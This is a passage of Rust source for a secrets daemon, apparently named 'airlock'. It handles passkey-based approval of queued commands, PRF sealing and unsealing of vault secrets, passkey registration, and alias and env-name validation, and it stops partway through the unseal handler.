/// True when an unexpired session exists for exactly this alias, uid and argv.
fn session_is_valid(
    sessions: &HashMap<SessionKey, Instant>,
    key: &SessionKey,
    now: Instant,
) -> bool {
    sessions
        .get(key)
        .is_some_and(|expires_at| *expires_at > now)
}

/// Opens a session for an approved `run` request, bound to its exact argv.
/// Returns false (and records nothing) for approvals that carry no argv.
fn record_session(
    sessions: &mut HashMap<SessionKey, Instant>,
    pending: &PendingRequest,
    ttl: Duration,
    now: Instant,
) -> bool {
    let Some(argv) = pending.argv.clone() else {
        return false;
    };
    sessions.insert((pending.alias.clone(), pending.uid, argv), now + ttl);
    true
}

fn purge_expired_sessions(sessions: &mut HashMap<SessionKey, Instant>) {
    let now = Instant::now();
    sessions.retain(|_, expires_at| *expires_at > now);
}

fn receive_client_stdio(
    stream: std::os::unix::net::UnixStream,
) -> Result<(std::os::unix::net::UnixStream, Option<ClientStdio>)> {
    stream.set_nonblocking(false)?;
    let fd = stream.as_raw_fd();
    let mut byte = [0u8; 1];
    let mut iov = [IoSliceMut::new(&mut byte)];
    let mut cmsgspace = nix::cmsg_space!([i32; 3]);
    let msg = recvmsg::<SockaddrStorage>(fd, &mut iov, Some(&mut cmsgspace), MsgFlags::empty())?;
    let bytes = msg.bytes;
    let mut fds = Vec::new();
    for cmsg in msg.cmsgs() {
        if let ControlMessageOwned::ScmRights(rights) = cmsg {
            fds.extend(rights);
        }
    }
    let _ = msg;
    let wants_fds = byte[0] == 1;
    if bytes == 0 {
        anyhow::bail!("client disconnected before sending preface");
    }

    let client_stdio = if wants_fds {
        if fds.len() < 3 {
            anyhow::bail!("missing stdio file descriptors from client");
        }
        let fds = [fds[0], fds[1], fds[2]];
        Some(ClientStdio::from_raw_fds(fds))
    } else {
        None
    };

    stream.set_nonblocking(true)?;
    Ok((stream, client_stdio))
}

async fn shutdown_signal() {
    #[cfg(unix)]
    {
        let mut term =
            unix::signal(SignalKind::terminate()).expect("failed to install SIGTERM handler");
        tokio::select! {
            _ = tokio_signal::ctrl_c() => {},
            _ = term.recv() => {},
        }
    }
    #[cfg(not(unix))]
    {
        let _ = tokio_signal::ctrl_c().await;
    }
}

/// Alias: `[A-Za-z0-9._-]{1,64}` (no leading dot).
fn valid_alias(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && !s.starts_with('.')
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

/// Environment variable name: `[A-Za-z_][A-Za-z0-9_]{0,127}`.
fn valid_env_key(s: &str) -> bool {
    let mut it = s.chars();
    matches!(it.next(), Some(c) if c.is_ascii_alphabetic() || c == '_')
        && s.len() <= 128
        && it.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Sends a seal (PRF) challenge. Shared by `request_seal` (value from the form or
/// generated by the listener) and `approve` of a `request_generate` request.
#[allow(clippy::too_many_arguments)]
async fn send_seal_challenge(
    state: &Arc<Mutex<DaemonState>>,
    manager: &PasskeyManager,
    response_tx: &Sender<DaemonResponse>,
    alias: &str,
    key: &str,
    secret_type: String,
    generate: Option<String>,
    request_id: Option<u64>,
) -> Result<()> {
    let prf_auths = {
        let guard = state.lock().await;
        guard
            .vault
            .list_prf_capable_authenticators()
            .map_err(|e| anyhow!(e))?
    };
    if prf_auths.is_empty() {
        let _ = response_tx
            .send(DaemonResponse::Error {
                code: 412,
                msg: "no PRF-capable passkeys registered. Run 'airlock admin register-passkey <alias> --prf'".into(),
            })
            .await;
        return Ok(());
    }

    let (challenge, auth_state) = manager.start_authentication(&prf_auths)?;
    let eval_salt = prf_eval_salt();
    let raw_opts = serde_json::to_string(&challenge)?;
    let options = augment_options_with_prf_eval(&raw_opts, &eval_salt).unwrap_or(raw_opts);

    let cred_id_b64 = URL_SAFE_NO_PAD.encode(&prf_auths[0].credential_id);
    let token = Uuid::new_v4().to_string();
    {
        let mut guard = state.lock().await;
        guard.pending_seals.insert(
            token.clone(),
            PendingSeal {
                alias: alias.to_string(),
                key: key.to_string(),
                secret_type,
                state: auth_state,
                generate: generate.clone(),
                request_id,
            },
        );
    }

    let label = match &generate {
        Some(kind) => format!("Generate {kind} → '{alias}.{key}'"),
        None => format!("Seal PRF secret '{alias}.{key}'"),
    };
    let seal_data = SealChallengeData {
        daemon_ephemeral_pub: String::new(), // used in Phase 6 migrate-to-prf
        prf_eval_salt: URL_SAFE_NO_PAD.encode(eval_salt),
        credential_id: cred_id_b64,
        generate,
        alias: alias.to_string(),
        key: key.to_string(),
        request_id,
    };
    let _ = response_tx
        .send(DaemonResponse::Challenge {
            label,
            token,
            options,
            mode: "seal".into(),
            data: Some(serde_json::to_string(&seal_data)?),
        })
        .await;
    Ok(())
}

async fn handle_admin_action(
    command: String,
    payload: Vec<u8>,
    state: Arc<Mutex<DaemonState>>,
    passkey: Option<Arc<PasskeyManager>>,
    response_tx: Sender<DaemonResponse>,
    uid: u32,
) -> Result<()> {
    match command.as_str() {
        "subscribe_events" => {
            // Only the target user (or root) may watch the approval queue.
            let allowed_uid = {
                let guard = state.lock().await;
                guard.target_uid.as_raw()
            };
            if uid != 0 && uid != allowed_uid {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 403,
                        msg: "uid not authorized".into(),
                    })
                    .await;
                return Ok(());
            }
            let (mut rx, mut notices) = {
                let guard = state.lock().await;
                (guard.events_tx.subscribe(), guard.notices_tx.subscribe())
            };
            // Replay currently-pending requests so a fresh listener sees outstanding ones.
            {
                let guard = state.lock().await;
                for (id, p) in guard.pending.iter() {
                    let _ = response_tx
                        .send(DaemonResponse::Event {
                            request_id: *id,
                            alias: p.alias.clone(),
                            command: p.command.clone(),
                        })
                        .await;
                }
            }
            loop {
                tokio::select! {
                    ev = rx.recv() => match ev {
                        Ok((request_id, alias, command)) => {
                            if response_tx
                                .send(DaemonResponse::Event {
                                    request_id,
                                    alias,
                                    command,
                                })
                                .await
                                .is_err()
                            {
                                break;
                            }
                        }
                        Err(broadcast::error::RecvError::Lagged(_)) => continue,
                        Err(broadcast::error::RecvError::Closed) => break,
                    },
                    notice = notices.recv() => match notice {
                        Ok(kind) => {
                            if response_tx
                                .send(DaemonResponse::Notice { kind })
                                .await
                                .is_err()
                            {
                                break;
                            }
                        }
                        Err(broadcast::error::RecvError::Lagged(_)) => continue,
                        Err(broadcast::error::RecvError::Closed) => break,
                    },
                }
            }
            return Ok(());
        }
        "login_challenge" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let authenticators = {
                let guard = state.lock().await;
                guard.vault.list_authenticators().map_err(|e| anyhow!(e))?
            };
            if authenticators.is_empty() {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 412,
                        msg: "no passkeys registered".into(),
                    })
                    .await;
                return Ok(());
            }
            let (challenge, auth_state) = manager.start_authentication(&authenticators)?;
            let token = Uuid::new_v4().to_string();
            {
                let mut guard = state.lock().await;
                guard.login_sessions.insert(token.clone(), auth_state);
            }
            let options = serde_json::to_string(&challenge)?;
            let _ = response_tx
                .send(DaemonResponse::Challenge {
                    label: "Airlock listener login".into(),
                    token,
                    options,
                    mode: "login".into(),
                    data: None,
                })
                .await;
            return Ok(());
        }
        "login_verify" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must include token and assertion"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token field"))?;
            let assertion = req
                .get("assertion")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing assertion field"))?;
            let session = {
                let mut guard = state.lock().await;
                guard.login_sessions.remove(token)
            };
            let Some(auth_state) = session else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "login session not found".into(),
                    })
                    .await;
                return Ok(());
            };
            match manager.finish_authentication(assertion, &auth_state) {
                Ok(_) => {
                    let _ = response_tx
                        .send(DaemonResponse::Ok {
                            message: "login verified".into(),
                        })
                        .await;
                }
                Err(e) => {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 401,
                            msg: format!("login failed: {e}"),
                        })
                        .await;
                }
            }
            return Ok(());
        }
        "approve" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("admin payload must be JSON {{\"request_id\": number}}"))?;
            let req_id = req
                .get("request_id")
                .and_then(|v| v.as_u64())
                .ok_or_else(|| anyhow!("missing request_id field"))?;
            let requested = req
                .get("ttl_secs")
                .and_then(|v| v.as_u64())
                .map(Duration::from_secs);
            let ttl = match check_session_ttl(requested, max_session_length()) {
                Ok(ttl) => ttl,
                Err(msg) => {
                    let _ = response_tx
                        .send(DaemonResponse::Error { code: 400, msg })
                        .await;
                    return Ok(());
                }
            };
            info!("passkey approval requested for #{req_id}");

            // `admin generate`: approval = seal with a value generated in the browser.
            let generate = {
                let guard = state.lock().await;
                guard
                    .pending
                    .get(&req_id)
                    .and_then(|p| p.generate.clone().map(|g| (p.alias.clone(), g)))
            };
            if let Some((alias, (key, kind))) = generate {
                send_seal_challenge(
                    &state,
                    &manager,
                    &response_tx,
                    &alias,
                    &key,
                    "EnvVar".into(),
                    Some(kind),
                    Some(req_id),
                )
                .await?;
                return Ok(());
            }

            // Check if this alias uses PRF (Tier C) secrets.
            let (alias, is_prf) = {
                let guard = state.lock().await;
                let alias = guard
                    .pending
                    .get(&req_id)
                    .map(|p| p.alias.clone())
                    .unwrap_or_default();
                let is_prf = guard.vault.has_prf_secrets(&alias).unwrap_or(false);
                (alias, is_prf)
            };

            if is_prf {
                // Tier C: start PRF unseal flow.
                let prf_auths = {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .list_prf_capable_authenticators()
                        .map_err(|e| anyhow!(e))?
                };
                if prf_auths.is_empty() {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 412,
                            msg: "no PRF-capable passkeys registered".into(),
                        })
                        .await;
                    return Ok(());
                }
                let secrets_with_deks = {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .get_prf_secrets_with_deks(&alias)
                        .map_err(|e| anyhow!(e))?
                };
                let eval_salt = prf_eval_salt();
                let cred_id_bytes = &prf_auths[0].credential_id;
                let items: Vec<UnsealItem> = secrets_with_deks
                    .iter()
                    .filter_map(|(secret, deks)| {
                        deks.iter()
                            .find(|d| {
                                d.wrap_method == "prf"
                                    && (d.credential_id.as_deref()
                                        == Some(cred_id_bytes.as_slice()))
                            })
                            .map(|dek| UnsealItem {
                                key: secret.key.clone(),
                                value_iv: URL_SAFE_NO_PAD.encode(&secret.value_iv),
                                value_ct: URL_SAFE_NO_PAD.encode(&secret.value_ct),
                                hkdf_salt: URL_SAFE_NO_PAD.encode(&dek.hkdf_salt),
                                wrap_iv: URL_SAFE_NO_PAD.encode(&dek.wrap_iv),
                                wrapped_dek: URL_SAFE_NO_PAD.encode(&dek.wrapped_dek),
                                prf_eval_salt: URL_SAFE_NO_PAD
                                    .encode(dek.prf_eval_salt.as_deref().unwrap_or(&eval_salt)),
                                credential_id: URL_SAFE_NO_PAD.encode(cred_id_bytes),
                            })
                    })
                    .collect();

                let receiver = crate::sealed::SealedBoxReceiver::generate();
                let daemon_ephemeral_pub = URL_SAFE_NO_PAD.encode(receiver.public_key_bytes);

                let unseal_data = UnsealChallengeData {
                    daemon_ephemeral_pub,
                    items,
                };

                let (challenge, auth_state) = manager.start_authentication(&prf_auths)?;
                let raw_opts = serde_json::to_string(&challenge)?;
                let options =
                    augment_options_with_prf_eval(&raw_opts, &eval_salt).unwrap_or(raw_opts);

                let token = Uuid::new_v4().to_string();
                let notify = {
                    let guard = state.lock().await;
                    guard.pending.get(&req_id).map(|p| p.notify.clone())
                };
                let Some(notify) = notify else {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 404,
                            msg: format!("request #{req_id} not pending"),
                        })
                        .await;
                    return Ok(());
                };
                {
                    let mut guard = state.lock().await;
                    guard.pending_unseals.insert(
                        token.clone(),
                        PendingUnseal {
                            request_id: req_id,
                            notify,
                            state: auth_state,
                            receiver,
                        },
                    );
                }
                let _ = response_tx
                    .send(DaemonResponse::Challenge {
                        label: format!("PRF unseal for request #{req_id}"),
                        token,
                        options,
                        mode: "unseal".into(),
                        data: Some(serde_json::to_string(&unseal_data)?),
                    })
                    .await;
            } else {
                // Tier A: standard passkey approval.
                let authenticators = {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .list_authenticators()
                        .map_err(|err| anyhow!(err))?
                };
                if authenticators.is_empty() {
                    warn!("auth failed: no passkeys in database");
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 412,
                            msg: "no passkeys registered. Run 'airlock admin register-passkey'"
                                .into(),
                        })
                        .await;
                    return Ok(());
                }
                let (challenge, auth_state) = manager.start_authentication(&authenticators)?;
                let token = Uuid::new_v4().to_string();
                {
                    let mut guard = state.lock().await;
                    guard.passkey_authentications.insert(
                        token.clone(),
                        PasskeyAuthenticationSession {
                            request_id: req_id,
                            state: auth_state,
                            ttl,
                        },
                    );
                }
                let options = serde_json::to_string(&challenge)?;
                let _ = response_tx
                    .send(DaemonResponse::Challenge {
                        label: format!("Passkey approval for request #{req_id}"),
                        token,
                        options,
                        mode: "authenticate".into(),
                        data: None,
                    })
                    .await;
            }
        }
        "submit_passkey_approval" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must include token and credential"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token field"))?;
            let credential = req
                .get("credential")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing credential field"))?;
            let session = {
                let mut guard = state.lock().await;
                guard.passkey_authentications.remove(token)
            };
            let Some(session) = session else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "passkey session not found".into(),
                    })
                    .await;
                return Ok(());
            };
            let _ = manager.finish_authentication(credential, &session.state)?;
            let req_id = session.request_id;
            let pending = {
                let mut guard = state.lock().await;
                guard.pending.remove(&req_id)
            };
            let Some(pending) = pending else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "request not pending".into(),
                    })
                    .await;
                return Ok(());
            };
            if let Some(ttl) = session.ttl {
                let mut guard = state.lock().await;
                purge_expired_sessions(&mut guard.sessions);
                if !record_session(&mut guard.sessions, &pending, ttl, Instant::now()) {
                    info!("#{req_id}: --for ignored, only `run` approvals open a session");
                }
            }
            pending.notify.notify_one();
            info!("passkey approval granted for #{req_id}");
            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: format!("request #{req_id} approved via passkey"),
                })
                .await;
        }
        "register_passkey" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            handle_register_passkey(payload, state, &manager, response_tx, uid).await?;
        }
        "authorize_passkey_registration" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            handle_authorize_passkey_registration(payload, state, &manager, response_tx, uid)
                .await?;
        }
        "complete_passkey_registration" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must include token and credential"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token field"))?;
            let credential = req
                .get("credential")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing credential field"))?;
            let session = {
                let mut guard = state.lock().await;
                guard.passkey_registrations.remove(token)
            };
            let Some(session) = session else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "passkey session not found".into(),
                    })
                    .await;
                return Ok(());
            };
            // Frontend may include prf_capable in the credential JSON; strip it before
            // passing to finish_registration (webauthn-rs doesn't know this field).
            let prf_capable = {
                let mut v: serde_json::Value = serde_json::from_str(credential)
                    .map_err(|_| anyhow!("credential is not valid JSON"))?;
                let capable = v
                    .as_object_mut()
                    .and_then(|m| m.remove("prf_capable"))
                    .and_then(|f| f.as_bool())
                    .unwrap_or(false);
                (capable, v.to_string())
            };
            let (is_prf_capable, credential_clean) = prf_capable;

            let mut record = manager.finish_registration(&credential_clean, &session.state)?;
            record.alias = session.alias;
            {
                let guard = state.lock().await;
                guard.vault.store_authenticator(&record)?;
                if is_prf_capable {
                    if let Err(e) = guard.vault.set_prf_capable(&record.credential_id, true) {
                        warn!("set_prf_capable failed: {e}");
                    } else {
                        info!(
                            "marked credential as PRF-capable for alias '{}'",
                            record.alias
                        );
                    }
                }
            }
            info!("passkey registered for alias '{}'", record.alias);
            {
                // Every registration → push to all devices: if it was not the owner, they learn
                // about it at once (the passkey itself does not say who added it).
                let guard = state.lock().await;
                let _ = guard.notices_tx.send(NOTICE_PASSKEY_REGISTERED.into());
            }
            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: if is_prf_capable {
                        "passkey registered (PRF-capable)".into()
                    } else {
                        "passkey registered".into()
                    },
                })
                .await;
        }
        "request_seal" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{alias, key, type}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;
            let key = req
                .get("key")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing key"))?;
            let secret_type = req
                .get("type")
                .and_then(|v| v.as_str())
                .unwrap_or("EnvVar")
                .to_string();
            let generate = req
                .get("generate")
                .and_then(|v| v.as_str())
                .map(str::to_string);
            if let Some(kind) = &generate {
                if !GENERATE_KINDS.contains(&kind.as_str()) {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 400,
                            msg: format!("unknown kind '{kind}' (allowed: {GENERATE_KINDS:?})"),
                        })
                        .await;
                    return Ok(());
                }
                if !valid_alias(alias) || !valid_env_key(key) {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 400,
                            msg: "invalid alias or env name".into(),
                        })
                        .await;
                    return Ok(());
                }
                let exists = {
                    let guard = state.lock().await;
                    guard.vault.alias_exists(alias).map_err(|e| anyhow!(e))?
                };
                if exists {
                    let _ = response_tx
                        .send(DaemonResponse::Error {
                            code: 409,
                            msg: format!(
                                "alias '{alias}' already exists — generate refuses to overwrite"
                            ),
                        })
                        .await;
                    return Ok(());
                }
            }
            send_seal_challenge(
                &state,
                &manager,
                &response_tx,
                alias,
                key,
                secret_type,
                generate,
                None,
            )
            .await?;
        }
        "submit_seal" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{token, seal_submit}}"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token"))?;
            let seal_submit_str = req
                .get("seal_submit")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing seal_submit"))?;
            let submit: SealSubmit = serde_json::from_str(seal_submit_str)
                .map_err(|e| anyhow!("invalid SealSubmit JSON: {e}"))?;

            let pending = {
                let mut guard = state.lock().await;
                guard.pending_seals.remove(token)
            };
            let Some(pending) = pending else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "unknown or expired seal token".into(),
                    })
                    .await;
                return Ok(());
            };

            // Verify WebAuthn assertion (PRF output stays in browser — server never sees it).
            let assertion_str = serde_json::to_string(&submit.assertion)
                .map_err(|e| anyhow!("serialize assertion: {e}"))?;
            manager
                .finish_authentication(&assertion_str, &pending.state)
                .map_err(|e| anyhow!("WebAuthn assertion verify failed: {e}"))?;

            let value_iv = URL_SAFE_NO_PAD
                .decode(&submit.value_iv)
                .context("decode value_iv")?;
            let value_ct = URL_SAFE_NO_PAD
                .decode(&submit.value_ct)
                .context("decode value_ct")?;
            let secret_type: SecretType = pending
                .secret_type
                .parse()
                .map_err(|_| anyhow!("invalid secret_type: {}", pending.secret_type))?;
            let uid = {
                let guard = state.lock().await;
                guard.target_uid.as_raw()
            };

            let generated_public = match &pending.generate {
                None => None,
                Some(kind) => {
                    let public = submit.public.clone().unwrap_or_default();
                    if !public_matches_kind(kind, &public) {
                        let _ = response_tx
                            .send(DaemonResponse::Error {
                                code: 400,
                                msg: format!("missing or malformed public part for {kind}"),
                            })
                            .await;
                        return Ok(());
                    }
                    let exists = {
                        let guard = state.lock().await;
                        guard
                            .vault
                            .alias_exists(&pending.alias)
                            .map_err(|e| anyhow!(e))?
                    };
                    if exists {
                        let _ = response_tx
                            .send(DaemonResponse::Error {
                                code: 409,
                                msg: format!("alias '{}' already exists", pending.alias),
                            })
                            .await;
                        return Ok(());
                    }
                    Some((kind.clone(), public))
                }
            };

            let secret_id = {
                let guard = state.lock().await;
                guard
                    .vault
                    .add_prf_secret(
                        &pending.alias,
                        &pending.key,
                        secret_type,
                        &value_iv,
                        &value_ct,
                        uid,
                    )
                    .map_err(|e| anyhow!(e))?
            };

            for wrap in &submit.wraps {
                let hkdf_salt = URL_SAFE_NO_PAD
                    .decode(&wrap.hkdf_salt)
                    .context("decode hkdf_salt")?;
                let wrap_iv = URL_SAFE_NO_PAD.decode(&wrap.iv).context("decode wrap.iv")?;
                let wrapped_dek = URL_SAFE_NO_PAD
                    .decode(&wrap.wrapped_dek)
                    .context("decode wrapped_dek")?;
                let cred_id = wrap
                    .credential_id
                    .as_deref()
                    .map(|s| URL_SAFE_NO_PAD.decode(s))
                    .transpose()
                    .context("decode credential_id")?;
                let prf_salt = wrap
                    .prf_eval_salt
                    .as_deref()
                    .map(|s| URL_SAFE_NO_PAD.decode(s))
                    .transpose()
                    .context("decode prf_eval_salt")?;
                {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .add_wrapped_dek(
                            secret_id,
                            &wrap.method,
                            cred_id.as_deref(),
                            prf_salt.as_deref(),
                            &hkdf_salt,
                            &wrap_iv,
                            &wrapped_dek,
                            wrap.label.as_deref(),
                        )
                        .map_err(|e| anyhow!(e))?;
                }
            }

            info!(
                "PRF secret sealed: alias='{}' key='{}'",
                pending.alias, pending.key
            );
            let message = match generated_public {
                None => format!("sealed '{}.{}'", pending.alias, pending.key),
                Some((kind, public)) => {
                    let mut guard = state.lock().await;
                    guard
                        .vault
                        .set_public_info(&pending.alias, &pending.key, &kind, &public)
                        .map_err(|e| anyhow!(e))?;
                    if let Some(id) = pending.request_id {
                        if let Some(p) = guard.pending.remove(&id) {
                            guard.generated.insert(id, public.clone());
                            p.notify.notify_one();
                        }
                    }
                    info!(
                        "generated {kind} for '{}.{}' (request {:?})",
                        pending.alias, pending.key, pending.request_id
                    );
                    format!("generated '{}.{}'\n{public}", pending.alias, pending.key)
                }
            };
            let _ = response_tx.send(DaemonResponse::Ok { message }).await;
        }
        "request_generate" => {
            if passkey.is_none() {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            }
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{alias, key, kind}}"))?;
            let field = |name: &str| {
                req.get(name)
                    .and_then(|v| v.as_str())
                    .map(str::to_string)
                    .unwrap_or_default()
            };
            let (alias, key, kind) = (field("alias"), field("key"), field("kind"));
            let invalid = if !GENERATE_KINDS.contains(&kind.as_str()) {
                Some((
                    400,
                    format!("unknown kind '{kind}' (allowed: {GENERATE_KINDS:?})"),
                ))
            } else if !valid_alias(&alias) {
                Some((400, format!("invalid alias '{alias}'")))
            } else if !valid_env_key(&key) {
                Some((400, format!("invalid env name '{key}'")))
            } else {
                let guard = state.lock().await;
                if guard.vault.alias_exists(&alias).map_err(|e| anyhow!(e))? {
                    Some((
                        409,
                        format!("alias '{alias}' already exists — generate refuses to overwrite"),
                    ))
                } else if guard
                    .vault
                    .list_prf_capable_authenticators()
                    .map_err(|e| anyhow!(e))?
                    .is_empty()
                {
                    Some((412, "no PRF-capable passkeys registered".to_string()))
                } else {
                    None
                }
            };
            if let Some((code, msg)) = invalid {
                let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                return Ok(());
            }

            let command = format!("generate {kind} → {alias}.{key}");
            let notify = Arc::new(Notify::new());
            let req_id = {
                let mut guard = state.lock().await;
                let id = guard.next_request_id;
                guard.next_request_id += 1;
                guard.pending.insert(
                    id,
                    PendingRequest {
                        alias: alias.clone(),
                        uid,
                        notify: notify.clone(),
                        command: command.clone(),
                        argv: None,
                        generate: Some((key.clone(), kind.clone())),
                    },
                );
                let _ = guard.events_tx.send((id, alias.clone(), command));
                id
            };
            info!("queued generate #{req_id}: {kind} → '{alias}.{key}'");
            let _ = response_tx
                .send(DaemonResponse::Pending {
                    request_id: req_id,
                    needs_approval: true,
                })
                .await;
            let waited = tokio::time::timeout(APPROVAL_TIMEOUT, notify.notified()).await;
            let public = {
                let mut guard = state.lock().await;
                guard.pending.remove(&req_id);
                guard.generated.remove(&req_id)
            };
            let resp = match (waited, public) {
                (_, Some(public)) => DaemonResponse::Ok { message: public },
                (Err(_), None) => DaemonResponse::Error {
                    code: 408,
                    msg: format!(
                        "approval timed out after {}s — no one approved on the listener",
                        APPROVAL_TIMEOUT.as_secs()
                    ),
                },
                (Ok(()), None) => DaemonResponse::Error {
                    code: 500,
                    msg: "generate finished without a public part".into(),
                },
            };
            let _ = response_tx.send(resp).await;
        }
        "get_public" => {
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{alias}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;
            let rows = {
                let guard = state.lock().await;
                guard
                    .vault
                    .list_public_info(alias)
                    .map_err(|e| anyhow!(e))?
            };
            let resp = if rows.is_empty() {
                DaemonResponse::Error {
                    code: 404,
                    msg: format!("no public part stored for '{alias}'"),
                }
            } else {
                let message = rows
                    .iter()
                    .map(|(key, kind, public)| format!("{key}\t{kind}\t{public}"))
                    .collect::<Vec<_>>()
                    .join("\n");
                DaemonResponse::Ok { message }
            };
            let _ = response_tx.send(resp).await;
        }
        "submit_unseal" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{token, unseal_submit}}"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token"))?;
            let unseal_submit_str = req
                .get("unseal_submit")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing unseal_submit"))?;
            let submit: UnsealSubmit = serde_json::from_str(unseal_submit_str)
                .map_err(|e| anyhow!("invalid UnsealSubmit JSON: {e}"))?;

            let pending = {
                let mut guard = state.lock().await;
                guard.pending_unseals.remove(token)
            };
            let Some(pending) = pending else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "unknown or expired unseal token".into(),
                    })
                    .await;
                return Ok(());
            };

            let assertion_str = serde_json::to_string(&submit.assertion)
                .map_err(|e| anyhow!("serialize assertion: {e}"))?;
            manager
                .finish_authentication(&assertion_str, &pending.state)
                .map_err(|e| anyhow!("WebAuthn assertion verify failed: {e}"))?;

            let browser_pub_bytes = URL_SAFE_NO_PAD
                .decode(&submit.browser_ephemeral_pub)
                .context("decode browser_ephemeral_pub")?;
            let browser_pub: [u8; 32] = browser_pub_bytes
                .try_into()
                .map_err(|_| anyhow!("browser_ephemeral_pub must be 32 bytes"))?;
            let nonce = URL_SAFE_NO_PAD
                .decode(&submit.nonce)
                .context("decode nonce")?;
            let ct = URL_SAFE_NO_PAD.decode(&submit.ct).context("decode ct")?;
            let mut plaintext = Zeroizing::new(
                pending
                    .receiver
                    .open(&browser_pub, &nonce, &ct)
                    .map_err(|e| anyhow!("SalsaBox open failed: {e}"))?,
            );

            let mut secrets: HashMap<String, String> = serde_json::from_slice(&plaintext)
                .map_err(|e| anyhow!("invalid unsealed secrets JSON: {e}"))?;
            plaintext.zeroize();
            drop(plaintext);

            let req_id = pending.request_id;
            {
                let mut guard = state.lock().await;
                guard.unsealed.insert(req_id, secrets.clone());
                // Remove pending entry so session-cache logic stays clean.
                guard.pending.remove(&req_id);
            }
            for v in secrets.values_mut() {
                v.zeroize();
            }
            secrets.clear();
            pending.notify.notify_one();

            info!("PRF unseal complete for #{req_id}");
